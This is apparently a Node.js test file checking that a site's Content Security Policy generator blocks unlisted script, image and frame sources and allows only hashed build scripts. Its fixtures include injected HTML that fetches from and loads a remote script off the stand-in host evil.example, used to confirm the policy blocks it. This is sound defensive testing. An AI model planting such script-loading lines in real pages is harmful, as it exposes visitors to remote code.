import test from 'node:test';
import assert from 'node:assert/strict';
import { pagePolicy, scriptHashes } from './csp.mjs';
import { manifestProblems } from './appManifest.mjs';

const html =
  '<html><head></head><body><script>fetch("https://evil.example/x"); document.head.append(Object.assign(document.createElement("script"),{src:"https://evil.example/a.js"}))</script></body></html>';
const plugin = {
  role: 'plugin',
  name: 'P',
  publisher: 'Morpheme',
  license: 'MIT',
  icon: 'Palette',
  description: 'P.',
  version: '1.0.0',
  morpheme: '^1.0.0',
};

test('a plugin that loads a script gets no new host in the site policy', () => {
  assert.deepEqual(manifestProblems(plugin, ['app.json']), []);
  const policy = pagePolicy(html, { site: {} });
  assert.doesNotMatch(policy, /evil\.example/);
  assert.match(policy, /script-src 'self' 'sha256-[^;]*;/);
  assert.match(policy, /connect-src 'self';/);
});

test('a page drawn on request runs only the scripts the build knows', () => {
  const known = '<script>known()</script>';
  const added = '<script>added()</script><script src="https://evil.example/a.js"></script><img src="https://evil.example/a.png">';
  const policy = pagePolicy(known + added, { built: scriptHashes(known) });
  assert.ok(policy.includes(scriptHashes(known)[0]));
  assert.ok(!policy.includes(scriptHashes(added)[0]));
  assert.doesNotMatch(policy, /evil\.example/);
});

const elsewhere =
  '<script src="https://a.example/a.js"></script><iframe src="https://a.example/map"></iframe><img src="https://a.example/a.png" srcset="https://b.example/b.png 2x">';

test('a page that loads from another address gets it in the policy only when it is listed', () => {
  for (const editor of [false, true]) assert.doesNotMatch(pagePolicy(elsewhere, { editor }), /[ab]\.example/);
  const listed = pagePolicy(elsewhere, { site: { script: ['https://a.example'], img: ['https://b.example'] } });
  assert.match(listed, /script-src 'self' https:\/\/a\.example;/);
  assert.match(listed, /img-src 'self' data: https:\/\/b\.example;/);
  assert.match(listed, /frame-src 'none';/);
});

test('the player of an outside video is allowed only on a page with a video from there', () => {
  assert.match(pagePolicy('<a href="https://www.youtube.com/watch?v=a">A</a>', {}), /frame-src 'none';/);
  assert.match(
    pagePolicy('<a data-video="https://www.youtube-nocookie.com/embed/a?autoplay=1">A</a>', {}),
    /frame-src https:\/\/www\.youtube-nocookie\.com;/,
  );
  assert.match(
    pagePolicy('<li data-carousel-video="https://player.vimeo.com/video/1">A</li>', { built: [] }),
    /frame-src https:\/\/player\.vimeo\.com;/,
  );
});
